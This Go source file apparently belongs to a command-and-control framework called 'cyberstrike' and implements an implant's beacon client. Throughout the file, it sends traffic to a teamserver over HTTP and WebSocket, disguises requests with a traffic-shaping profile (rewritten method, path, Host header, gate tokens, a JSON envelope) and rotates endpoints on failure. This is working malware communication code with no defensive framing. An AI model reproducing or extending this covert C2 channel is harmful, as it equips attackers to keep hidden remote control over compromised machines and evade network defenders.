package main

import (
	"context"
	"errors"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/cyberstrike/cyberstrike/internal/shaping"
)

// postBeaconHTTP sends one direct beacon-shaped request/response using the
// embedded shaping profile: method/path/host/headers/gate token are rewritten
// and the L2 payload is wrapped in the profile's JSON envelope. The Teamserver
// gateway decodes active-profile requests on their public path.
func (c *implantClient) postBeaconHTTP(ctx context.Context, ep endpointState, body []byte, transportID string, header map[string]string) ([]byte, int, error) {
	if c.profile == nil {
		return nil, 0, errors.New("implant: beacon shaping requires a profile")
	}
	shaped, err := shaping.EncodeRequest(*c.profile, c.edgeKey, c.cfg.ListenerID, c.profileVersion, body, time.Now().UTC())
	if err != nil {
		return nil, 0, fmt.Errorf("implant: beacon encode: %w", err)
	}
	for k, v := range header {
		shaped.Header[k] = v
	}
	urlStr := strings.TrimRight(ep.URL, "/") + shaped.Path
	if shaped.Query != "" {
		urlStr += "?" + shaped.Query
	}
	data, status, err := c.postRaw(ctx, shaped.Method, urlStr, shaped.Host, shaped.Header, shaped.Body)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: beacon post: %w", err)
	}
	if status < 200 || status >= 300 {
		return data, status, nil
	}
	decoded, err := shaping.DecodeResponsePayload(*c.profile, data)
	if err != nil {
		c.rotateEndpoint()
		return nil, status, fmt.Errorf("implant: beacon decode: %w", err)
	}
	return decoded, status, nil
}

// beaconWSURL resolves the public shaped WebSocket upgrade URL.
func (c *implantClient) beaconWSURL(ep endpointState) (string, error) {
	if c.profile == nil {
		return "", errors.New("implant: beacon ws requires a shaping profile")
	}
	if !c.profile.MethodAllowed(http.MethodGet) {
		return "", errors.New("implant: beacon ws profile does not allow GET")
	}
	if len(c.profile.Paths) == 0 {
		return "", errors.New("implant: beacon ws profile has no paths")
	}
	return strings.TrimRight(ep.URL, "/") + c.profile.Paths[0], nil
}

// postBeaconWS carries action frames over a direct beacon-shaped RFC6455
// session: the upgrade carries the L1 gate token/Host from the profile and
// each message body is re-wrapped in the shaping JSON envelope.
func (c *implantClient) postBeaconWS(ctx context.Context, ep endpointState, body []byte, transportID string) ([]byte, int, error) {
	if err := ctx.Err(); err != nil {
		return nil, 0, err
	}
	wsBase, err := c.beaconWSURL(ep)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, err
	}
	cacheKey := "beacon|" + wsBase + "|" + c.profile.DefaultRequestHost()
	if c.ws == nil || c.wsEndpoint != cacheKey {
		if c.ws != nil {
			c.ws.close()
			c.ws = nil
		}
		dialCtx, cancel := context.WithTimeout(ctx, 15*time.Second)
		defer cancel()
		wsConn, status, derr := c.dialBeaconWS(dialCtx, wsBase)
		if derr != nil {
			c.rotateEndpoint()
			return nil, status, fmt.Errorf("implant: beacon ws dial %s: %w", wsBase, derr)
		}
		c.ws = wsConn
		c.wsEndpoint = cacheKey
	}
	frame := buildCarrierActionFrame(body, transportID)
	shaped, err := shaping.EncodeRequest(*c.profile, c.edgeKey, c.cfg.ListenerID, c.profileVersion, frame, time.Now().UTC())
	if err != nil {
		return nil, 0, err
	}
	raw, err := c.ws.exchangeRaw(shaped.Body)
	if err != nil {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: beacon ws exchange: %w", err)
	}
	decoded, err := shaping.DecodeResponsePayload(*c.profile, raw)
	if err != nil {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: beacon ws response: %w", err)
	}
	out, status, errMsg, derr := decodeWSGatewayReply(decoded)
	if derr != nil {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: beacon ws reply: %w", derr)
	}
	if status != http.StatusOK {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		return []byte(errMsg), status, nil
	}
	return out, http.StatusOK, nil
}

func (c *implantClient) dialBeaconWS(ctx context.Context, wsBase string) (*wsClient, int, error) {
	token, _, err := shaping.GenerateGateToken(*c.profile, c.edgeKey, c.cfg.ListenerID, c.profileVersion, time.Now().UTC())
	if err != nil {
		return nil, 0, fmt.Errorf("implant: beacon ws gate token: %w", err)
	}
	headers := map[string]string{}
	if host := c.profile.DefaultRequestHost(); host != "" {
		headers["Host"] = host
	}
	dialURL := wsBase
	if c.profile.Gate.TokenIn == shaping.TokenInQuery {
		sep := "?"
		if strings.Contains(dialURL, "?") {
			sep = "&"
		}
		dialURL += sep + url.QueryEscape(c.profile.Gate.TokenParam) + "=" + url.QueryEscape(token)
	} else {
		headers[c.profile.Gate.TokenHeader] = token
	}
	return wsDialWithDialer(ctx, dialURL, headers, c.dialContext, c.tlsBase)
}
